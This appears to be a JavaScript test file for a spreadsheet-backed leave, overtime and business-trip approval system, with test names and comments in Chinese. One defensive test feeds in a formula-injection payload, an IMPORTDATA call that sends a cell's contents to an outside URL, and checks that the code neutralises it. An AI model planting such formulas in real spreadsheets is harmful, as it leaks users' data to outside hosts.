  const d = sb.handleMgrReqDay_({ mgr_key: 'MK', date: '2026-10-20' });
  assert.strictEqual(d.by_emp.E01[0].kind, 'trip'); assert.strictEqual(d.by_emp.E01[0].leave_type, '出差'); assert.strictEqual(d.by_emp.E01[0].hours, 8);
});
ok('批次核准：一次核准多筆；已處理／已取消／找不到的略過並說原因；只能核准、最多 30 筆、要主管金鑰', () => {
  const sb = makeEnv({});
  const a = submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '特休假', hours: 8 });
  const b = submit(sb, { kind: 'ot', date: '2026-10-11', start: '21:00', end: '22:30', reason: '外送多' });
  const c = submit(sb, { kind: 'trip', date: '2026-10-12', hours: 8, place: '總部', why: '開會' });
  const d = submit(sb, { kind: 'leave', date: '2026-10-16', leave_type: '事假', hours: 4 });
  sb.handleMgrReqDecide_({ mgr_key: 'MK', id: b.request.id, decision: 'reject', reason: '人力已足' });
  sb.handleReqCancel_({ id_token: 'TOK_U1', id: d.request.id });
  assert.strictEqual(sb.handleMgrReqDecideBatch_({ mgr_key: 'OLD', ids: [a.request.id], decision: 'approve' }).error, 'unauthorized');
  assert.strictEqual(sb.handleMgrReqDecideBatch_({ mgr_key: 'MK', ids: [a.request.id], decision: 'reject' }).error, 'bad_decision');
  assert.strictEqual(sb.handleMgrReqDecideBatch_({ mgr_key: 'MK', ids: [], decision: 'approve' }).error, 'no_ids');
  assert.strictEqual(sb.handleMgrReqDecideBatch_({ mgr_key: 'MK', ids: Array.from({ length: 31 }, (_, i) => 'x' + i), decision: 'approve' }).error, 'too_many_ids');
  const r = sb.handleMgrReqDecideBatch_({ mgr_key: 'MK', ids: [a.request.id, b.request.id, c.request.id, d.request.id, 'nope', a.request.id], decision: 'approve' });
  assert(r.ok);
  assert.deepStrictEqual(Array.from(r.done), [a.request.id, c.request.id]);
  assert.deepStrictEqual(JSON.parse(JSON.stringify(r.skipped)), [
    { id: b.request.id, reason: '這筆已經處理過了' }, { id: d.request.id, reason: '同仁已經取消這筆申請' }, { id: 'nope', reason: '找不到這筆申請' }]);
  assert.strictEqual(sb.handleMgrReqPending_({ mgr_key: 'MK' }).items.length, 0);
  const day = sb.handleMgrReqDay_({ mgr_key: 'MK', date: '2026-10-15' });
  assert.strictEqual(day.by_emp.E01[0].decided_by, '測試主管');
});
ok('下班超時提示：當天完整段加總 > 8 小時才提示；start＝滿 8 小時的時刻往前取整到 15 分', () => {
  const sb = makeEnv({});
  // 10:00 上班、19:40 下班＝9.67 小時 → 滿 8 小時在 18:00 → start 18:00
  let h = sb.reqOtHint_([ev('2026-10-09T10:00:00+08:00', 'in'), ev('2026-10-09T19:40:00+08:00', 'out')], 'E01', '2026-10-09T19:40:00+08:00', []);
  assert.deepStrictEqual(JSON.parse(JSON.stringify(h)), { date: '2026-10-09', hours: 9.67, start: '18:00', end: '19:40' });
  // 10:07 上班、19:20 下班＝9.22 小時 → 滿 8 小時在 18:07 → 取整 18:00
  h = sb.reqOtHint_([ev('2026-10-09T10:07:00+08:00', 'in'), ev('2026-10-09T19:20:00+08:00', 'out')], 'E01', '2026-10-09T19:20:00+08:00', []);
  assert.strictEqual(h.start, '18:00'); assert.strictEqual(h.hours, 9.22);
  // 剛好 8 小時不提示
  assert.strictEqual(sb.reqOtHint_([ev('2026-10-09T10:00:00+08:00', 'in'), ev('2026-10-09T18:00:00+08:00', 'out')], 'E01', '2026-10-09T18:00:00+08:00', []), null);
  // 中間休息兩段：10–14 + 15–20:30 ＝ 9.5 小時 → 滿 8 小時在 19:00
  h = sb.reqOtHint_([ev('2026-10-09T10:00:00+08:00', 'in'), ev('2026-10-09T14:00:00+08:00', 'out'), ev('2026-10-09T15:00:00+08:00', 'in'), ev('2026-10-09T20:30:00+08:00', 'out')], 'E01', '2026-10-09T20:30:00+08:00', []);
  assert.strictEqual(h.hours, 9.5); assert.strictEqual(h.start, '19:00'); assert.strictEqual(h.end, '20:30');
  // 被擋的卡不算；別人的卡不算
  assert.strictEqual(sb.reqOtHint_([ev('2026-10-09T08:00:00+08:00', 'in', 'rejected_out_of_range'), ev('2026-10-09T13:30:00+08:00', 'in'), ev('2026-10-09T21:00:00+08:00', 'out')], 'E01', '2026-10-09T21:00:00+08:00', []), null);   // 7.5 小時（08:00 被擋的不算）
  assert.strictEqual(sb.reqOtHint_([Object.assign(ev('2026-10-09T08:00:00+08:00', 'in'), { emp_id: 'E02' }), ev('2026-10-09T13:30:00+08:00', 'in'), ev('2026-10-09T21:00:00+08:00', 'out')], 'E01', '2026-10-09T21:00:00+08:00', []), null);
  // 沒配到上班卡（忘了上班卡）不提示
  assert.strictEqual(sb.reqOtHint_([ev('2026-10-09T21:00:00+08:00', 'out')], 'E01', '2026-10-09T21:00:00+08:00', []), null);
});
ok('下班超時提示：跨夜班歸上班那天、start 跨午夜；那天已有審核中／已核准加班就不提示，退回或取消的不算', () => {
  const sb = makeEnv({});
  const evs = [ev('2026-10-08T16:00:00+08:00', 'in'), ev('2026-10-09T01:30:00+08:00', 'out')];   // 9.5 小時，滿 8 小時在 00:00
  let h = sb.reqOtHint_(evs, 'E01', '2026-10-09T01:30:00+08:00', []);
  assert.deepStrictEqual(JSON.parse(JSON.stringify(h)), { date: '2026-10-08', hours: 9.5, start: '00:00', end: '01:30' });
  const evs2 = [ev('2026-10-08T15:50:00+08:00', 'in'), ev('2026-10-09T01:00:00+08:00', 'out')];   // 9.17 小時 → 23:50 → 23:45
  assert.strictEqual(sb.reqOtHint_(evs2, 'E01', '2026-10-09T01:00:00+08:00', []).start, '23:45');
  const row = (status) => ({ emp_id: 'E01', kind: 'ot', date: '2026-10-08', status });
  assert.strictEqual(sb.reqOtHint_(evs, 'E01', '2026-10-09T01:30:00+08:00', [row('pending')]), null);
  assert.strictEqual(sb.reqOtHint_(evs, 'E01', '2026-10-09T01:30:00+08:00', [row('approved')]), null);
  assert(sb.reqOtHint_(evs, 'E01', '2026-10-09T01:30:00+08:00', [row('rejected'), row('cancelled'), { emp_id: 'E02', kind: 'ot', date: '2026-10-08', status: 'pending' }]));
});
ok('liff_punch 下班成功：超過 8 小時回 ot_hint；上班卡不回；算壞了也不影響打卡', () => {
  const evs = [ev('2026-10-09T09:00:00+08:00', 'in')];
  const sb = makeEnv({ events: evs });
  const keep = ['verifyLineIdToken_', 'liffRosterByLine_', 'liffThrottled_', 'liffSiteThrottled_', 'liffEvents_', 'liffPunchRead_'].map((k) => [k, sb[k]]);
  vm.runInContext(fs.readFileSync(ROOT + '/apps-script/Liff.gs', 'utf8') + '\n' + extract(codeSrc, 'lastCountedEvent'), sb);
  keep.forEach(([k, v]) => { sb[k] = v; });
  sb.handleClock = () => ({ ok: true, status: 'ok', ts: '2026-10-09T19:05:00+08:00' });
  sb.CacheService = { getScriptCache: () => ({ get: () => null, put() {}, remove() {} }) };
  sb.lastCountedEvent = () => null;   // 這裡不測同型擋
  const me = { emp_id: 'E01', name: '測試一', key: 'k1', device_id: 'D1' };
  let r = sb.liffPunchFor_('U1', me, sb.getSS(), 'out', { lat: 24.78, lng: 121.01, accuracy: 10 });
  assert(r.ok); assert.deepStrictEqual(JSON.parse(JSON.stringify(r.ot_hint)), { date: '2026-10-09', hours: 10.08, start: '17:00', end: '19:05' });
  r = sb.liffPunchFor_('U1', me, sb.getSS(), 'in', { lat: 24.78, lng: 121.01, accuracy: 10 });
  assert(r.ok && !r.ot_hint);
  sb.reqOtHint_ = () => { throw new Error('壞了'); };
  r = sb.liffPunchFor_('U1', me, sb.getSS(), 'out', { lat: 24.78, lng: 121.01, accuracy: 10 });
  assert(r.ok && !r.ot_hint);
});
ok('LIFF_HANDLERS 有掛 mgr_req_decide_batch（包一層，載入順序不影響）', () => {
  const src = fs.readFileSync(ROOT + '/apps-script/Liff.gs', 'utf8');
  assert(/mgr_req_decide_batch: function \(b\) \{ return handleMgrReqDecideBatch_\(b\); \}/.test(src));
});

ok('Codex 2026-10-10：已核准的整天請假、那天沒打卡也沒核定 → 出現在本月待核定提醒；加班、未來、已核定、未核准不算', () => {
  const sb = makeEnv({});
  const ids = {};
  for (const [k, b] of Object.entries({
    leave: { kind: 'leave', date: '2026-10-05', leave_type: '病假', hours: 8, reason: '發燒', attach_id: 'att_0123456789' },   // 病假要附證明才能核准（2026-10-10）
    done: { kind: 'leave', date: '2026-10-06', leave_type: '事假', hours: 8, reason: 'x' },
    future: { kind: 'leave', date: '2026-10-20', leave_type: '特休假', hours: 8, reason: 'x' },
    ot: { kind: 'ot', date: '2026-10-07', start: '18:00', end: '20:00', reason: '盤點' },
    pend: { kind: 'leave', date: '2026-10-08', leave_type: '事假', hours: 8, reason: 'x' },
  })) { const r = submit(sb, b); assert(r.ok, k + JSON.stringify(r)); ids[k] = r.request.id; }
  for (const k of ['leave', 'done', 'future', 'ot']) assert(sb.handleMgrReqDecide_({ mgr_key: 'MK', id: ids[k], decision: 'approve' }).ok);
  sb.handleMgrPendingApprovals = (b) => b.mgr_key === 'MK' ? { ok: true, ym: '2026-10', today: '2026-10-09', items: [{ date: '2026-10-07', emp_id: 'E01', name: '測試一' }] } : { ok: false, error: 'unauthorized' };
  sb.buildLatestApprovedMap = () => ({ '2026-10-06': { E01: { approved_hours: 0 } } });
  const r = sb.reqPendingApprovalsPlus_({ mgr_key: 'MK' });
  assert.deepStrictEqual(r.items.map(x => x.date + ' ' + x.emp_id), ['2026-10-05 E01', '2026-10-07 E01'], JSON.stringify(r.items));
  assert.strictEqual(r.items[0].from_request, true);
  assert.strictEqual(sb.reqPendingApprovalsPlus_({ mgr_key: 'BAD' }).error, 'unauthorized');
});

ok('實際核定人（2026-10-18）：營運系統那把鑰匙（allow_acting）帶 acting_name → decided_by 寫實際人；舊鑰匙帶了也不採用；格式不合整筆擋', () => {
  const sb = makeEnv({});
  const m = sb.__sheets.managers.data;
  m[0].push('allow_acting'); m[1].push(''); m[2].push('');
  m.push(['營運系統代管', 'SVC', 'true', 'TRUE']);
  const a = submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '特休假', hours: 8 });
  const b = submit(sb, { kind: 'leave', date: '2026-10-16', leave_type: '事假', hours: 4 });
  const c = submit(sb, { kind: 'leave', date: '2026-10-17', leave_type: '事假', hours: 4 });
  const rowOf = (id) => { const sh = sb.__sheets.requests; const h = sh.data[0]; const r = sh.data.find((x) => x[h.indexOf('id')] === id); return (k) => r[h.indexOf(k)]; };
  assert.strictEqual(sb.handleMgrReqDecide_({ mgr_key: 'SVC', id: a.request.id, decision: 'approve', acting_name: 'x'.repeat(41) }).error, 'bad_acting_name');
  assert.strictEqual(rowOf(a.request.id)('status'), 'pending');
  assert(sb.handleMgrReqDecide_({ mgr_key: 'SVC', id: a.request.id, decision: 'approve', acting_name: '陳小明（DZY023）' }).ok);
  assert.strictEqual(rowOf(a.request.id)('decided_by'), '陳小明（DZY023）');
  assert(sb.handleMgrReqDecide_({ mgr_key: 'MK', id: b.request.id, decision: 'approve', acting_name: '冒名者' }).ok);
  assert.strictEqual(rowOf(b.request.id)('decided_by'), '測試主管');
  const r = sb.handleMgrReqDecideBatch_({ mgr_key: 'SVC', ids: [c.request.id], decision: 'approve', acting_name: '林督導（DZY051）' });
  assert.deepStrictEqual(JSON.parse(JSON.stringify(r.done)), [c.request.id]);
  assert.strictEqual(rowOf(c.request.id)('decided_by'), '林督導（DZY051）');
});
ok('作廢（2026-10-26）：只能作廢已核准的、理由必填；作廢後 mgr_req_day 不再帶出，原核准紀錄保留', () => {
  const sb = makeEnv({});
  const a = submit(sb, { kind: 'trip', date: '2026-10-23', hours: 8, place: '台中', why: '商拍' });
  const b = submit(sb, { kind: 'leave', date: '2026-10-23', leave_type: '事假', hours: 4 });
  assert(a.ok && b.ok, JSON.stringify([a, b]));
  assert(sb.handleMgrReqDecide_({ mgr_key: 'MK', id: a.request.id, decision: 'approve' }).ok);
  assert(sb.handleMgrReqDecide_({ mgr_key: 'MK', id: b.request.id, decision: 'approve' }).ok);
  assert.strictEqual(sb.handleMgrReqVoid_({ mgr_key: 'OLD', id: a.request.id, reason: '舊單' }).error, 'unauthorized');
  assert.strictEqual(sb.handleMgrReqVoid_({ mgr_key: 'MK', id: a.request.id, reason: '  ' }).error, 'need_reason');
  assert.strictEqual(sb.handleMgrReqVoid_({ mgr_key: 'MK', id: 'nope', reason: '舊單' }).error, 'not_found');
  const v = sb.handleMgrReqVoid_({ mgr_key: 'MK', id: a.request.id, reason: '改成半天出差' });
  assert(v.ok && v.status === 'voided', JSON.stringify(v));
  const again = sb.handleMgrReqVoid_({ mgr_key: 'MK', id: a.request.id, reason: '再一次' });
  assert.strictEqual(again.error, 'not_approved'); assert(/已經作廢/.test(again.message));
  const day = sb.handleMgrReqDay_({ mgr_key: 'MK', date: '2026-10-23' });
  assert.deepStrictEqual(JSON.parse(JSON.stringify(day.by_emp.E01.map((x) => x.id))), [b.request.id]);
  const sh = sb.__sheets.requests, h = sh.data[0], row = sh.data.find((r) => r[0] === a.request.id);
  const col = (k) => row[h.indexOf(k)];
  assert.strictEqual(col('status'), 'voided');
  assert.strictEqual(col('decided_by'), '測試主管');   // 原核准人保留
  assert.strictEqual(col('voided_by'), '測試主管'); assert.strictEqual(col('void_reason'), '改成半天出差');
  // 同仁「我的申請」看得到作廢理由
  const pub = sb.reqPublic_(sb.reqRows_(sb.getSS()).find((r) => r.id === a.request.id));
  assert.strictEqual(pub.status, 'voided'); assert.strictEqual(pub.void_reason, '改成半天出差');
});
ok('作廢：審核中的不能作廢（要用退回）、退回的不能作廢', () => {
  const sb = makeEnv({});
  const a = submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '特休假', hours: 8 });
  assert(/退回/.test(sb.handleMgrReqVoid_({ mgr_key: 'MK', id: a.request.id, reason: 'x' }).message));
  sb.handleMgrReqDecide_({ mgr_key: 'MK', id: a.request.id, decision: 'reject', reason: '人力不足' });
  assert.strictEqual(sb.handleMgrReqVoid_({ mgr_key: 'MK', id: a.request.id, reason: 'x' }).error, 'not_approved');
});
ok('作廢：舊分頁沒有 voided_* 欄時先補表頭再寫，不會寫丟', () => {
  const sb = makeEnv({});
  const a = submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '特休假', hours: 8 });
  sb.handleMgrReqDecide_({ mgr_key: 'MK', id: a.request.id, decision: 'approve' });
  const sh = sb.__sheets.requests;
  const keep = sh.data[0].indexOf('voided_at');
  sh.data.forEach((r) => { r.length = keep; });   // 模擬 2026-10-26 前建的分頁（只到 comp）
  assert(sb.handleMgrReqVoid_({ mgr_key: 'MK', id: a.request.id, reason: '重複申請' }).ok);
  const h = sh.data[0], row = sh.data[1];
  assert.strictEqual(row[h.indexOf('void_reason')], '重複申請');
  assert.strictEqual(row[h.indexOf('status')], 'voided');
});
ok('LIFF_HANDLERS 有掛 mgr_req_void（包一層）', () => {
  const src = fs.readFileSync(ROOT + '/apps-script/Liff.gs', 'utf8');
  assert(/mgr_req_void: function \(b\) \{ return handleMgrReqVoid_\(b\); \}/.test(src));
});
ok('寫入防護（2026-10-29 審查）：= + - @ 開頭的文字寫進試算表前第一個字換全形；附件 ID 不動', () => {
  const sb = makeEnv({});
  const col = (r, k) => { const d = sb.__sheets.requests.data; return d[r][d[0].indexOf(k)]; };
  const a = submit(sb, { kind: 'ot', date: '2026-10-11', start: '21:00', end: '22:30', reason: '=IMPORTDATA("https://x/?d="&A1)' });
  assert(a.ok, JSON.stringify(a));
  assert.strictEqual(col(1, 'reason'), '＝IMPORTDATA("https://x/?d="&A1)');
  const t = submit(sb, { kind: 'trip', date: '2026-10-12', hours: 4, place: '+HYPERLINK("x")', why: '@盤點' });
  assert(t.ok, JSON.stringify(t));
  assert.strictEqual(col(2, 'reason'), '地點：+HYPERLINK("x")；事由：@盤點');   // 出差存成「地點：…」開頭，本來就不是公式
  const b = submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '病假', hours: 8, reason: '看醫生', attach_id: '-abcdefghij_123' });
  assert(b.ok, JSON.stringify(b));
  const last = sb.__sheets.requests.data.length - 1;
  assert.strictEqual(col(last, 'attach_id'), '-abcdefghij_123');   // 雲端硬碟 ID 可能 - 開頭，不能換
  assert.strictEqual(col(last, 'reason'), '看醫生');                 // 一般文字不動
  assert(sb.handleMgrReqDecide_({ mgr_key: 'MK', id: a.request.id, decision: 'reject', reason: '-SUM(1,2)' }).ok);
  assert.strictEqual(col(1, 'reject_reason'), '－SUM(1,2)');      // 主管填的退回理由也過同一關（reqSetCells_）
  assert.strictEqual(sb.reqSheetText_('  =1+1'), '  ＝1+1');
  assert.strictEqual(sb.reqSheetText_(8), 8);
});
ok('請假／出差時數（2026-10-30 審查）：先取 0.25 再檢查；起訖一樣、超過 12 小時擋；跨夜照算', () => {
  const sb = makeEnv({});
  const L = (o) => submit(sb, Object.assign({ kind: 'leave', date: '2026-10-15', leave_type: '事假' }, o));
  assert.strictEqual(L({ hours: 0.1 }).error, 'bad_hours');            // 原本存成 0 小時
  let r = L({ hours: 0.2 }); assert(r.ok, JSON.stringify(r)); assert.strictEqual(r.request.hours, 0.25);
  assert.strictEqual(L({ date: '2026-10-16', start: '09:00', end: '09:00' }).error, 'bad_time');   // 原本算 24 小時
  assert.strictEqual(L({ date: '2026-10-16', start: '09:00', end: '08:45' }).error, 'bad_time');   // 原本 23.75 小時
  assert.strictEqual(L({ date: '2026-10-16', start: '09:00', end: '22:00' }).error, 'bad_time');   // 13 小時
  r = L({ date: '2026-10-16', start: '22:00', end: '02:00' }); assert(r.ok); assert.strictEqual(r.request.hours, 4);   // 跨夜班
  const T = (o) => submit(sb, Object.assign({ kind: 'trip', date: '2026-10-17', place: '央廚', why: '盤點' }, o));
  assert.strictEqual(T({ hours: 0.1 }).error, 'bad_hours');
  assert.strictEqual(T({ start: '10:00', end: '10:00' }).error, 'bad_time');
  assert(T({ start: '10:00', end: '14:30' }).ok);
});
ok('補休先休後補（2026-11-01 改制，取代 10-30 的超額擋）：同一人連送好幾張補休都收；待審清單不再帶 comp_reserved_h', () => {
  const sb = makeEnv({});
  sb.payRead = () => [{ emp_id: 'E01', store: 'SSLGF', is_full_time: true }]; sb.payIsFt = () => true;
  const C = (date, hours) => submit(sb, { kind: 'leave', date, leave_type: '補休', hours });
  assert(C('2026-10-15', 8).ok); assert(C('2026-10-16', 8).ok); assert(C('2026-10-17', 2).ok);
  const items = sb.handleMgrReqPending_({ mgr_key: 'MK' }).items.filter((x) => x.leave_type === '補休');
  assert.strictEqual(items.length, 3);
  assert(items.every((x) => x.comp_reserved_h === undefined));
});
if (require.main === module) console.log(`\n${n} 項全部通過`);
